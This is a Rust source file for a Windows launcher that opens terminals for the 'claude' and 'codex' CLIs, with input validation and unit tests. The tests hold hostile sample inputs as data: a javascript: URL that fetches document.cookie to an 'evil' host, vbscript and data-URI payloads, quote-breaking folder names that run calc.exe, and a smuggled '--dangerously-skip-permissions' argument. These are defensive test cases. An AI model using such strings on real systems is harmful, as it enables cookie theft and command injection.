const TERMINAL_PROGRAMS: [&str; 2] = ["claude", "codex"];

                                                                                                                                                                                                                                                






fn unsafe_in_quotes(s: &str) -> Option<char> {
    s.chars().find(|c| *c == '"' || *c == '%' || *c == '\n' || *c == '\r' || *c == '\0')
}

                                                        
pub fn check_terminal_cwd(cwd: &str) -> Result<String, String> {
    let c = cwd.trim().trim_end_matches(['\\', '/']);
    if c.is_empty() {
        return Err("that folder name was empty".into());
    }
    if let Some(ch) = unsafe_in_quotes(c) {
        return Err(format!(
            "that folder name contains {ch:?}, which a command line would act on, so no terminal was opened"
        ));
    }
    let p = std::path::Path::new(c);
                                                                                               
                                                                                  
    let b = c.as_bytes();
    let looks_local = b.len() > 2 && b[0].is_ascii_alphabetic() && b[1] == b':' && (b[2] == b'\\' || b[2] == b'/');
    if !looks_local {
        return Err(format!("{c} is not an absolute path on a local drive, so no terminal was opened"));
    }
    if !p.is_dir() {
        return Err(format!("{c} is not a folder that exists, so no terminal was opened"));
    }
    Ok(c.to_string())
}

                                                                                          
   
                                                                                
pub fn terminal_command(program: &str, prompt: Option<&str>, cwd: Option<&str>, have_wt: bool) -> Result<(String, String), String> {
    let prog = program.trim().to_ascii_lowercase();
    if !TERMINAL_PROGRAMS.contains(&prog.as_str()) {
        return Err(format!("{program} is not a session program Wren opens a terminal for"));
    }
    let dir = match cwd {
        Some(c) if !c.trim().is_empty() => Some(check_terminal_cwd(c)?),
        _ => None,
    };
    let said = prompt.map(str::trim).filter(|p| !p.is_empty());
    if let Some(p) = said {
        if let Some(ch) = unsafe_in_quotes(p) {
            return Err(format!(
                "that first message contains {ch:?}, which a command line would act on. Start the session without it and type the message in the terminal."
            ));
        }
        if p.chars().count() > 2000 {
            return Err("that first message is too long for a command line. Start the session and paste it in the terminal.".into());
        }
    }
                                                                                                
                                                                                                  
                                                                       
      
                                                                                              
                                                                                              
                                                                                               
    let quoted = said.map(|p| format!(" \"{}{p}\"", if p.starts_with('-') || p.starts_with('/') { " " } else { "" })).unwrap_or_default();
                                                                                                                                                                                               




    let semicolon = quoted.contains(';') || dir.as_deref().is_some_and(|c| c.contains(';'));
    if have_wt && !semicolon {
        let d = dir.map(|c| format!("-d \"{c}\" ")).unwrap_or_default();
        Ok(("wt.exe".into(), format!("{d}cmd /k {prog}{quoted}")))
    } else {
        let cd = dir.map(|c| format!("cd /d \"{c}\" && ")).unwrap_or_default();
        Ok(("cmd.exe".into(), format!("/k {cd}{prog}{quoted}")))
    }
}

                                                                                      
                                                                                             
                                                                                            
                                                    
pub fn signin_command(which: &str, have_wt: bool) -> Result<(String, String), String> {
    let line = match which {
        "claude-token" => "claude setup-token",
        "claude" => "claude auth login",
        "codex" => "codex login",
        _ => return Err(format!("{which} is not a sign-in Wren opens a terminal for")),
    };
    Ok(if have_wt { ("wt.exe".into(), format!("cmd /k {line}")) } else { ("cmd.exe".into(), format!("/k {line}")) })
}

                                                                                   
pub fn open_signin(which: &str) -> Result<(), String> {
    let (exe, args) = signin_command(which, crate::procs::which("wt").is_some())?;
    shell_open(&exe, Some(&args))
}

#[cfg(test)]
mod signin_tests {
    use super::signin_command;

    #[test]
    fn only_the_three_fixed_lines_can_be_opened() {
        assert_eq!(signin_command("claude-token", true).unwrap(), ("wt.exe".to_string(), "cmd /k claude setup-token".to_string()));
        assert_eq!(signin_command("claude", false).unwrap(), ("cmd.exe".to_string(), "/k claude auth login".to_string()));
        assert_eq!(signin_command("codex", false).unwrap().1, "/k codex login");
        for bad in ["", "claude setup-token", "claude-token & calc", "CLAUDE", "codex login && calc", "powershell"] {
            assert!(signin_command(bad, true).is_err(), "{bad:?} opened a terminal");
        }
    }
}

                                                                                    
  
                                                                                               
                                                                                                  
                                                                                                  
                         

                                                                                             
                                                                                            
                                                                                                 
                                                                 
pub fn project_name_ok(name: &str) -> bool {
    let n = name;
    if n.is_empty() || n.len() > 60 {
        return false;
    }
    if !n.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, ' ' | '-' | '_' | '.')) {
        return false;
    }
    let first = n.chars().next().unwrap();
    let last = n.chars().last().unwrap();
    if first == ' ' || first == '.' || last == ' ' || last == '.' {
        return false;
    }
    let stem = n.split('.').next().unwrap_or("").trim().to_ascii_uppercase();
    let device = matches!(stem.as_str(), "CON" | "PRN" | "AUX" | "NUL")
        || ((stem.starts_with("COM") || stem.starts_with("LPT")) && stem.len() == 4 && stem.as_bytes()[3].is_ascii_digit() && stem.as_bytes()[3] != b'0');
    !device
}

                                                                                          
                                                                                      
pub fn projects_list(root: &str) -> Result<Vec<String>, String> {
    if path_kind(root) != "folder" {
        return Err(format!("{root} is not a folder on this PC"));
    }
    let mut names: Vec<String> = Vec::new();
    for entry in std::fs::read_dir(root.trim().trim_matches('"').trim()).map_err(|e| format!("could not read {root}: {e}"))? {
        let Ok(entry) = entry else { continue };
                                                                                                
        let Ok(kind) = entry.file_type() else { continue };
        if !kind.is_dir() || kind.is_symlink() {
            continue;
        }
        let Ok(name) = entry.file_name().into_string() else { continue };
        if name.starts_with('.') {
            continue;
        }
        names.push(name);
        if names.len() >= 500 {
            break;
        }
    }
    names.sort_by_key(|n| n.to_lowercase());
    Ok(names)
}

                                                                                               
                                                                                               
                                                                          
pub fn project_make(root: &str, name: &str) -> Result<String, String> {
    if path_kind(root) != "folder" {
        return Err(format!("{root} is not a folder on this PC"));
    }
    if !project_name_ok(name) {
        return Err(format!("\"{name}\" cannot be a folder name here"));
    }
    let path = std::path::Path::new(root.trim().trim_matches('"').trim()).join(name);
    match std::fs::symlink_metadata(&path) {
        Ok(m) if m.is_dir() && !m.file_type().is_symlink() => {}
        Ok(_) => return Err(format!("{} is already there and is not a plain folder", path.display())),
        Err(_) => std::fs::create_dir(&path).map_err(|e| format!("could not make {}: {e}", path.display()))?,
    }
    Ok(path.to_string_lossy().into_owned())
}

                                                                                   
                                                                                                 
                                                                                                
                                                                          
pub fn claude_app_args(session: &str) -> Result<Vec<String>, String> {
    let s = session.trim();
    let shape = [8usize, 4, 4, 4, 12];
    let parts: Vec<&str> = s.split('-').collect();
    let ok = parts.len() == 5 && parts.iter().zip(shape).all(|(p, n)| p.len() == n && p.chars().all(|c| c.is_ascii_hexdigit()));
    if !ok {
        return Err("that is not a Claude Code session id".into());
    }
    Ok(vec!["--desktop".into(), "--resume".into(), s.to_ascii_lowercase()])
}

                                                                                                 
                                                          
pub fn open_in_claude_app(cwd: &str, session: &str) -> Result<(), String> {
    use std::os::windows::process::CommandExt;
    let args = claude_app_args(session)?;
    if path_kind(cwd) != "folder" {
        return Err(format!("{cwd} is not a folder on this PC any more"));
    }
    let program = crate::procs::which("claude").ok_or_else(|| "Claude Code is not installed, so there is nothing to open the session with".to_string())?;
    let mut cmd = std::process::Command::new(program);
    cmd.args(&args)
        .current_dir(cwd.trim().trim_matches('"').trim())
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .creation_flags(0x0800_0000);                                                        
                                                                                               
                                                                
    cmd.spawn().map(|_| ()).map_err(|e| format!("could not start Claude Code: {e}"))
}

#[cfg(test)]
mod project_tests {
    use super::*;

    #[test]
    fn a_project_name_is_one_plain_folder_level() {
        for ok in ["site", "My Site", "wren-2", "a_b.c", "x", "Report 2026"] {
            assert!(project_name_ok(ok), "{ok:?} should be allowed");
        }
        for bad in ["", " ", ".", "..", ".git", "a/b", "a\\b", "..\\up", "C:", "c:\\x", "name ", " name", "name.", "a\"b", "a|b", "a*b", "a?b", "a<b", "tab\tname", "new\nline", "CON", "con", "nul.txt", "COM1", "lpt9.log", "caf\u{e9}"] {
            assert!(!project_name_ok(bad), "{bad:?} should be refused");
        }
        assert!(!project_name_ok(&"a".repeat(61)));
        assert!(project_name_ok(&"a".repeat(60)));
                                                   
        for ok in ["COM0", "COM10", "CONSOLE", "nullable"] {
            assert!(project_name_ok(ok), "{ok:?} should be allowed");
        }
    }

    #[test]
    fn folders_are_listed_and_made_one_level_under_the_root_and_nowhere_else() {
        let root = std::env::temp_dir().join(format!("wren-c55-{}", std::process::id()));
        std::fs::create_dir_all(root.join("Alpha")).unwrap();
        std::fs::create_dir_all(root.join(".hidden")).unwrap();
        std::fs::write(root.join("a-file.txt"), b"x").unwrap();
        let r = root.to_string_lossy().into_owned();

        assert_eq!(projects_list(&r).unwrap(), vec!["Alpha".to_string()]);
        let made = project_make(&r, "beta site").unwrap();
        assert!(std::path::Path::new(&made).is_dir());
        assert_eq!(std::path::Path::new(&made).parent().unwrap(), root.as_path());
                                                                                     
        assert_eq!(project_make(&r, "beta site").unwrap(), made);
        assert_eq!(projects_list(&r).unwrap(), vec!["Alpha".to_string(), "beta site".to_string()]);
                                                          
        assert!(project_make(&r, "a-file.txt").is_err());
        for bad in ["..", "x\\y", "x/y", "..\\escape", ""] {
            assert!(project_make(&r, bad).is_err(), "{bad:?} was made");
        }
                                                     
        let missing = root.join("no-such-root").to_string_lossy().into_owned();
        assert!(project_make(&missing, "x").is_err());
        assert!(projects_list(&missing).is_err());
        assert!(!std::path::Path::new(&missing).exists());

                                                            
        std::fs::remove_file(root.join("a-file.txt")).unwrap();
        std::fs::remove_dir(root.join("beta site")).unwrap();
        std::fs::remove_dir(root.join(".hidden")).unwrap();
        std::fs::remove_dir(root.join("Alpha")).unwrap();
        std::fs::remove_dir(&root).unwrap();
    }

    #[test]
    fn only_a_session_id_becomes_an_argument() {
        assert_eq!(
            claude_app_args("B919E8D0-1c2d-4e5f-8a9b-0123456789ab").unwrap(),
            vec!["--desktop".to_string(), "--resume".to_string(), "b919e8d0-1c2d-4e5f-8a9b-0123456789ab".to_string()]
        );
        for bad in ["", "latest", "b919e8d0", "b919e8d0-1c2d-4e5f-8a9b-0123456789ab --dangerously-skip-permissions", "b919e8d0-1c2d-4e5f-8a9b-0123456789az", "--continue", "b919e8d0-1c2d-4e5f-8a9b-0123456789ab\n"] {
                                                                                                   
            if bad.trim() == "b919e8d0-1c2d-4e5f-8a9b-0123456789ab" {
                assert!(claude_app_args(bad).is_ok());
            } else {
                assert!(claude_app_args(bad).is_err(), "{bad:?} became an argument");
            }
        }
    }
}

                       
pub fn open_terminal(program: &str, prompt: Option<&str>, cwd: Option<&str>) -> Result<(), String> {
    let have_wt = crate::procs::which("wt").is_some();
    let (exe, args) = terminal_command(program, prompt, cwd, have_wt)?;
    shell_open(&exe, Some(&args))
}

#[cfg(test)]
mod open_guard_tests {
    use super::*;

                                                                                            
                                                                               
    #[test]
    fn schemes_that_run_code_are_refused() {
        for bad in [
            "javascript:fetch('http://evil/'+document.cookie)",
            "JavaScript:alert(1)",
            "vbscript:CreateObject(\"WScript.Shell\").Run(\"calc\")",
            "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
        ] {
            assert!(check_open_target(bad).is_err(), "{bad} must be refused");
        }
    }

                                                                      
    #[test]
    fn the_ordinary_targets_still_pass() {
        for ok in [
            "https://claude.ai/new?q=hello",
            "http://127.0.0.1:11434",
            "ms-settings:sound",
            r"C:\Users\someone\Documents\notes.txt",
            r"\\server\share\report.pdf",
            "spotify",
            "mailto:someone@example.com",
            "wren://panel/settings",
        ] {
            assert!(check_open_target(ok).is_ok(), "{ok} should still open: {:?}", check_open_target(ok));
        }
    }

                                                                                            
                                                 
    #[test]
    fn control_characters_are_refused() {
        assert!(check_open_target("https://example.com\nhttps://evil.example").is_err());
        assert!(check_open_target("").is_err());
        assert!(check_open_target("   ").is_err());
    }
}

#[cfg(test)]
mod terminal_tests {
    use super::*;

                                                                                              
                                                                                            
                                                 
    #[test]
    fn a_folder_name_that_would_close_the_quote_is_refused() {
        let hostile = "C:\\Users\\someone\" && start calc.exe && rem \"";
        let r = terminal_command("claude", Some("hello"), Some(hostile), false);
        assert!(r.is_err(), "a cwd with a quote in it must be refused, got {r:?}");
        let msg = r.unwrap_err();
        assert!(msg.contains("command line would act on"), "the reason should name the problem: {msg}");

                                                                                                
                   
        let wt_hostile = "C:\\x\" ; new-tab cmd /k calc ; rem \"";
        assert!(terminal_command("claude", Some("hello"), Some(wt_hostile), true).is_err());
    }

                                                                                                
                                                        
    #[test]
    fn a_folder_that_is_not_a_real_local_directory_is_refused() {
        for bad in [r"C:\does\not\exist\anywhere-12345", r"\\server\share", "relative/path", "..", "/etc"] {
            assert!(terminal_command("codex", None, Some(bad), false).is_err(), "{bad} must be refused");
        }
    }

                                                                       
    #[test]
    fn only_the_session_programs_get_a_terminal() {
        for bad in ["powershell", "cmd", "calc.exe", "claude.exe", "", "node"] {
            assert!(terminal_command(bad, None, None, false).is_err(), "{bad} must be refused");
        }
        assert!(terminal_command("claude", None, None, false).is_ok());
        assert!(terminal_command("CODEX", None, None, false).is_ok());
    }

                                                                                              
                                                                                                 
                
    #[test]
    fn a_first_message_that_a_command_line_would_change_is_refused() {
        assert!(terminal_command("claude", Some("look at %USERPROFILE%"), None, false).is_err());
        assert!(terminal_command("claude", Some("say \"hi\" to it"), None, false).is_err());
        assert!(terminal_command("claude", Some("line one\nline two"), None, false).is_err());
        assert!(terminal_command("claude", Some(&"x".repeat(2001)), None, false).is_err());
    }

                                                                                                 
                                                                         
    #[test]
    fn a_first_message_that_looks_like_a_flag_is_still_a_message() {
        for prog in ["claude", "codex"] {
            let (_, args) = terminal_command(prog, Some("--dangerously-skip-permissions"), None, false).expect("should build");
            assert_eq!(args, format!("/k {prog} \" --dangerously-skip-permissions\""));
            let (_, args) = terminal_command(prog, Some("  -p do the thing"), None, true).expect("should build");
            assert_eq!(args, format!("cmd /k {prog} \" -p do the thing\""));
        }
        let (_, args) = terminal_command("claude", Some("fix the auth bug"), None, false).expect("should build");
        assert_eq!(args, "/k claude \"fix the auth bug\"");
    }

                                                                                                 
                                                                                               
                   
    #[test]
    fn a_first_message_that_looks_like_a_command_is_still_a_message() {
        for prog in ["claude", "codex"] {
            let (_, args) = terminal_command(prog, Some("/clear"), None, false).expect("should build");
            assert_eq!(args, format!("/k {prog} \" /clear\""));
            let (_, args) = terminal_command(prog, Some("   /code-review the diff"), None, true).expect("should build");
            assert_eq!(args, format!("cmd /k {prog} \" /code-review the diff\""));
        }
        let (_, args) = terminal_command("claude", Some("what does /clear do"), None, false).expect("should build");
        assert_eq!(args, "/k claude \"what does /clear do\"");
    }

                                                                                            
                                                                                               
    #[test]
    fn a_semicolon_never_reaches_windows_terminal() {
        let (exe, args) = terminal_command("claude", Some("fix the test; then run it"), None, true).expect("should build");
        assert_eq!(exe, "cmd.exe", "a message with a semicolon went to Windows Terminal");
        assert_eq!(args, "/k claude \"fix the test; then run it\"");
        let (exe, _) = terminal_command("claude", Some("fix the test, then run it"), None, true).expect("should build");
        assert_eq!(exe, "wt.exe", "an ordinary message still gets Windows Terminal");
    }

                                                                                             
    #[test]
    fn the_ordinary_command_lines_are_what_we_expect() {
        let here = std::env::temp_dir();
        let dir = here.to_string_lossy().trim_end_matches(['\\', '/']).to_string();

        let (exe, args) = terminal_command("claude", Some("fix the auth bug"), Some(&dir), false).expect("should build");
        assert_eq!(exe, "cmd.exe");
        assert_eq!(args, format!("/k cd /d \"{dir}\" && claude \"fix the auth bug\""));

        let (exe, args) = terminal_command("codex", None, Some(&dir), true).expect("should build");
        assert_eq!(exe, "wt.exe");
        assert_eq!(args, format!("-d \"{dir}\" cmd /k codex"));

                                                                                             
        let (_, args) = terminal_command("claude", Some("read a & b | c (now)"), None, false).expect("should build");
        assert_eq!(args, "/k claude \"read a & b | c (now)\"");
    }
}
